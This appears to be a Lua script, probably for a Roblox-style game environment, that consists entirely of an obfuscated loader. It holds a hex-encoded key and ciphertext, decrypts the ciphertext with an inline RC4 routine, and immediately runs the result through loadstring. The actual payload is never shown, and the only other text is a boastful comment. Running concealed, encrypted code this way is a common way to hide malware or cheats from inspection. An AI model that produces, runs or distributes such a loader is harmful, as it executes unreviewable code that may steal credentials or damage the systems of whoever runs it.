--[[ ⚓ El Capitan on top ]]
local k="4efeaf9ed85c0c558af9fc18812a679eb63846ce7577ac6efa368322cf9766bf"
local d="ee8145ff7043a454e755206a74c6d68c986aef4460702e00af231f746cc7581526ba516f56e8125865d954c9d1b9d5fceeee42b9e0b8872002229bb50b86c434dced66ddbc4883654531f7915093136f02b9d5b7044159dd6e83dc1a7de6c7d5a0489812892c278f9f8b605deac9dba7d25835c37dc9e03fb736bd7e0cd432cc90f0882adda629fa05bd97b503dad0c52e0cfce87abf93e9e11a6d25528301a1b85d354e571458d8c2e65bb30f9df487d7022919dd21bc7cb0adc381d5b07ed3844f52e86f4b9da610cb6ceba315d7695bf7a7b4e6e86e58834d976ba4c7d4367f5a2a8fc959b1feb949655ac47d8c121b52f65539953e7fa5a875ba29266aaa7b251b155bb81581595f1615d63cb5189047fd4c932b6e54d435086fbc9d9ce08c7f7d35457ee7619ae745930a53cf8271bd9e198284e26b99f93983d3271ce59ac2966926cdfc5977ac21a928d5d405b7e2c36ae58f022d2e7adbba6d1a5d0233ac9b814847a17d33fe6223c1f08f56bd3222e16fbd6d901edbb4d2a999718cad2ba4b406377b845b17a2f4649e8222ff06f6718f6cd5394f0d4577018ba5360a4cb25b7607530b9bdd82444a6a2e729ace8bee96e742a577e07d2bc4c52f09ca55f8c1d7a1fee20233227222abe800ea6fbffae74aa7afc547b93352e30f50b5213e12b6ddabec1ea4fbf38c0c0f057b05a8f81cb6f1972a12bed1cb13b12a21215c36a3548a00368a42a775ffed39eedcbf2dfdfce80be219c3ec0d61b94195f79216dc8baacf635a45b16c2155e378c3b0d97c824f1ed72ca45b6402888dd21bc5fd554752a6df2b53915b4e0dbdd0de140fe38b4cf1f89f8dfbfdaac66c588fa8c880743c1af4b40ef72cc557633f2f931436a8951de99cc605b2fb4e8870346406a245b965544dcd80ce231a619260895e6c6aaa613eadc37beffbef4ec41a704a2502f414416be2628565d9"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
